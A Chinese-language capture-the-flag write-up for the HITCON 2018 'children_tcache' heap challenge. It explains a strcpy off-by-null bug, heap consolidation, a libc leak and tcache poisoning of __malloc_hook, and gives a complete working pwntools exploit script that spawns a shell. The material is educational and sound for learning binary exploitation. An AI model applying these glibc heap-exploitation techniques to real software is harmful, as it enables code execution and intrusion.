# children_tcache（HITCON 2018 Quals · 246 分）WP

> 二进制：`children_tcache` ｜ libc：`2.27-3ubuntu1.6`（Ubuntu 18.04）
> 保护：**Full RELRO + PIE + Canary + NX**
> 本地跑法：`./ld-2.27.so --library-path . ./children_tcache`
> 归档：`22_children_tcache_2.27/`（二进制、libc、ld、exp）

---

## 一、题目功能

菜单三项：

```
1. New heap      2. Show heap      3. Delete heap      4. Exit
```

- `new_heap`：输入 `Size:`（≤ 0x2000）、`Data:`，最多 10 个槽位（`i > 9` 就拒绝）
- `show_heap`：输入 `Index:`，`puts()` 打印该块内容
- `delete_heap`：输入 `Index:`，**先把整块填成 `0xda`，再 free**，然后把指针置 NULL

**没有 edit 功能**，内容只能在 malloc 时写一次。

---

## 二、漏洞：`strcpy` 的 `\0` 造成 off-by-null

`new_heap` 核心逻辑：

```c
memset(stack_buf, 0, 8208);          // 栈缓冲区先清零
size = get_ll();                     // 最大 8192
if (size > 8192) exit(-2);
heap_buf = malloc(size);
read_into(stack_buf, size);          // 读 size 字节
strcpy(heap_buf, stack_buf);         // ★ 元凶
```

`strcpy` 的语义：拷到 `\0` 为止，**并且在末尾补一个 `\0`**。

所以当你写满 `usable` 字节（`usable = chunk_size - 8`，且 `malloc_size % 16 == 8` 时 `usable == malloc_size`），那个 `\0` 就落到**下一个 chunk 的 size 字段低字节**。

`B` 申请 `0x18` → chunk `0x20` → usable `0x18`，写满 `0x18` 字节后 `\0` 落在 **A2 的 size 低字节**：

```
A2 的 size = 0x101  =  0x100(chunk大小) | 0x01(PREV_INUSE)
被 \0 写成 → 0x100
              ↑ PREV_INUSE 被清零 = "我前面那块是空闲的"
              ↑ chunk 大小仍是 0x100（因为低字节本来就是 0x00）
```

**这就是为什么 A2 必须申请 `0xf8`**：这样 chunk size 是 `0x100`，低字节本来是 `0x00`，`\0` 只清掉 PREV_INUSE 位，不会破坏自身 size。如果 A2 是 `0x110` 的块（size 字段 `0x111`），`\0` 会把它写成 `0x100`，布局直接崩。

---

## 三、这题的额外障碍

| 障碍 | 后果 |
|---|---|
| **没有 edit** | 不能改已分配块的内容，只能靠"重新 malloc 再写" |
| **delete 时 memset 0xda** | free 后的 chunk 内容被冲掉，且会污染伪造的 `prev_size` 高位 |
| Full RELRO | GOT 写不了，只能打 `__malloc_hook` |

---

## 四、攻击链

### 布局

```
[ A1 ]          malloc(0xf8) → chunk 0x100     slot 0
[ B  ]          malloc(0x18) → chunk 0x20      slot 1
[ A2 ]          malloc(0xf8) → chunk 0x100     slot 2
```

`A2->prev_size` 位于 `B` 用户区的 `+0x10` 处（B 用户区共 0x18 字节）。

### 步骤

```
① 填满 tcache[0x100]：再 malloc(0xf8) × 7 然后全 free
   → 让下一步 free(A1) 绕过 tcache

② free(A1)  → 进 unsorted bin（等归类）
   free(B)   → 进 tcache[0x20]，腾出来才能重新写它

③ 扫地（关键）：
   for i in range(6):
       add(0x18 - i, 'B' * (0x18 - i))   # 每次都拿到 B（tcache 头）
       delete(0)                          # 放回 tcache 头
   目的：第 1 次写满 0x18 触发 \0 清掉 A2 的 PREV_INUSE；
        后面长度递减，把 B 区尾部的 0xda 逐字节写成 0，
        给 prev_size 腾出干净的高位

④ 写 prev_size：
   add(0x12, 'B'*0x10 + p16(0x120))
   → B 用户区偏移 0x10 处 = A2->prev_size = 0x120（= A1 0x100 + B 0x20）

⑤ free(A2) → glibc 看到 PREV_INUSE=0，向前合并：
   A1 + B + A2 = 0x220 大块（进 unsorted bin），B 被包在中间

⑥ 取空 tcache[0x100]（malloc 7 次 0xf8），
   再 malloc(0xf8) → 从大块切出 0x100，剩余 0x120 挂 unsorted

⑦ show(0) 泄漏：
   slot0 一直存着 B 的地址 = X+0x110 = remainder 的用户区起点
   remainder 的 fd = main_arena + 0x60 → leak
   libc_base = leak - 0x3ebca0

⑧ 收尾：tcache dup → 投毒 __malloc_hook → one_gadget → 触发 malloc
```

### 关键地址图（X = A1 chunk 头）

```
X          [ A1 ]  chunk 0x100        slot0 曾指向这里
X+0x100    [ B  ]  chunk 0x20
X+0x110           ← B 的用户区 = slot0 的地址 = remainder 的用户区起点
X+0x120    [ A2 ]  chunk 0x100
```

合并后大块 `0x220`，切走前 `0x100` 后 remainder 头在 `X+0x100`，其 user data 在 `X+0x110` → **正好是 slot0 指向的位置**，所以 `show(0)` 能读到 fd。

### 收尾三步

```
add(0x18, 'doubler')  # 把 unsorted 里剩下的 0x120 再切成 0x20，返回 B 的地址
delete(0); delete(2)  # 两个槽指向同一块 → tcache[0x20] 自环（2.27 无 key）
add(0x18, p64(malloc_hook))  # 第 1 次：返回 B，写 fd = malloc_hook
add(0x18, 'x')               # 第 2 次：返回 B，tcache 头变成 malloc_hook
add(0x18, p64(one_gadget))   # 第 3 次：返回 malloc_hook，写入 one_gadget
触发 malloc → execve("/bin/sh")
```

---

## 五、关键常量

| 名称 | 值 | 来源 |
|---|---|---|
| `SA`（A1/A2 申请大小） | `0xf8` → chunk `0x100` | 设计 |
| `SB`（B 申请大小） | `0x18` → chunk `0x20` | 设计 |
| `A2->prev_size` | `0x120` = `0x100 + 0x20` | 到 A1 chunk 头的总距离 |
| 合并后大块 | `0x220` | `0x100+0x20+0x100` |
| remainder | `0x120` | `0x220 - 0x100` |
| unsorted fd 偏移 | `0x3ebca0` = `main_arena + 0x60` | 2.27 |
| `__malloc_hook` | `0x3ebc30` | `libc.sym` |
| **one_gadget** | **`0x4f3c2`** | `one_gadget ./libc-2.27.so` |

> `0x3ebca0` 也可以动态算：`libc.sym['__malloc_hook'] + 0x70`
> （`+0x10` 到 main_arena，`+0x60` 到 bins[0]）

---

## 六、完整 exp（本地验证 4/4 通过）

```python
from pwn import *

context(arch='amd64', os='linux', log_level='info')

p = process(['./ld-2.27.so', '--library-path', '.', './children_tcache'])
libc = ELF('./libc-2.27.so', checksec=False)

MENU = b'Your choice: '
SA, SB = 0xf8, 0x18


def add(size, data):
    p.sendlineafter(MENU, b'1')
    p.sendlineafter(b'Size:', str(size).encode())
    p.sendlineafter(b'Data:', data)


def show(idx):
    p.sendlineafter(MENU, b'2')
    p.sendlineafter(b'Index:', str(idx).encode())
    return p.recvline().rstrip(b'\n')


def delete(idx):
    p.sendlineafter(MENU, b'3')
    p.sendlineafter(b'Index:', str(idx).encode())


# 1. 布局 A1 | B | A2
add(SA, b'A' * 0x10)          # 0 A1  chunk 0x100
add(SB, b'B' * 0x10)          # 1 B   chunk 0x20
add(SA, b'A' * 0x10)          # 2 A2  chunk 0x100

# 2. 填满 tcache[0x100]，强制 A1 走 unsorted
for _ in range(7):
    add(SA, b'C' * 0x8)       # 3~9
for i in range(3, 10):
    delete(i)

# 3. A1 -> unsorted bin, B -> tcache[0x20]
delete(0)
delete(1)

# 4. 扫地：清 0xda + 清 prev_size 高位
for i in range(6):
    add(SB - i, b'B' * (SB - i))
    delete(0)

# 5. 伪造 prev_size=0x120，\0 顺带清掉 A2 的 PREV_INUSE
add(SB - 6, b'B' * (SB - 8) + p16(SA + 8 + SB + 8))

# 6. free(A2) -> 向后合并成 0x220
delete(2)

# 7. 取空 tcache，再从大块切 0x100
for _ in range(7):
    add(SA, b'D' * 0x8)       # 1~7
add(SA, b'E' * 0x8)           # 8：剩余 0x120 挂 unsorted

# 8. 泄漏
raw = show(0)
leak = u64(raw[:6].ljust(8, b'\x00'))
libc_base = leak - 0x3ebca0
log.success('libc_base = %#x', libc_base)
assert libc_base & 0xfff == 0

# 9. 整理槽位
for i in range(1, 7):
    delete(i)
delete(8)
add(SA, b'HUE')               # 1
delete(7)

# 10. 再拿一次 B
add(SB, b'doubler')           # 2

# 11. 双释放 -> tcache dup
delete(0)
delete(2)

# 12. 投毒到 __malloc_hook
malloc_hook = libc_base + libc.sym['__malloc_hook']
one_gadget = libc_base + 0x4f3c2
add(SB, p64(malloc_hook))
add(SB, b'x')
add(SB, p64(one_gadget))

# 13. 触发
p.sendlineafter(MENU, b'1')
p.sendlineafter(b'Size:', b'0x30')

p.interactive()
```

---

## 七、踩坑记录（7 条）

1. **`prev_size` 要填"到目标空闲块头的总距离"，不是"中间那块的大小"**
   glibc 合并只跳一步：`p = chunk_at_offset(p, -prev_size)`，不会链式合并。
   填 `0x20`（只算 B）会落到 B 的头，对分配状态的 B 做 unlink → 崩。

2. **`prev_size` 只能用 `p16`，不能用 `p64`**
   `p64(0x120)` = `20 01 00 00 ...`，`strcpy` 遇到第 3 个字节的 `0x00` 就截断，后面全不写。
   用 `p16(0x120)` + `strcpy` 自补的 `\0`，再去靠"扫地"保证后面的字节都是 0。

3. **必须先扫地再写 prev_size**
   `delete` 会把块填成 `0xda`，`prev_size` 高位不处理就是 `0xdadada...`，合并算错。

4. **A2 必须是 `0xf8`（chunk `0x100`）**
   不然 `\0` 会把 A2 自己的 size 也改小，布局崩。

5. **切块必须正好 0x100**
   切多切少，remainder 的头就不落在 `X+0x100`，`show(0)` 读不到 fd。

6. **one_gadget 必须用本 libc 的 `0x4f3c2`**
   网上 `0x4f322` 对应 `2.27-3ubuntu1`，本题是 `2.27-3ubuntu1.6`。
   用错的表现：hook 写进去了，触发 malloc 后**没有任何反应**（进程继续跑）。

7. **`show(0)` 不是 `show(8)`**
   slot8 是切走的那块；泄漏点在 slot0 —— 它从第一步起就指向 B，而 B 的地址正好成了 remainder 的用户区起点。

---

## 八、验证结果

```
$ python3 exp.py
[+] libc_base = 0x7f...
$ whoami
kali
$ cat flag
flag{BOBOBObo}
```

（本地验证，4/4 次成功）

---

## 九、这题学到了什么（可迁移）

1. **`strcpy` 是 off-by-null 的常见来源**（另有 `buf[size]=0`、循环 `<=`、长度 +1 等 6 类，见 `堆题找漏洞_排查清单.md` §8）
2. **无 edit 不等于打不了**：`malloc` 本身就是"写"，配合重叠就能写到别人的头部
3. **`memset` 清扫**是很多题的障碍，解法是"用重复分配/释放把脏数据逐字节覆盖"
4. **bin 的 fd 是 libc 泄漏的通用入口**（unsorted = `main_arena+0x60`，smallbin 偏移不同）
5. **one_gadget 偏移必须自己跑**（同版本不同小版本都可能不同）
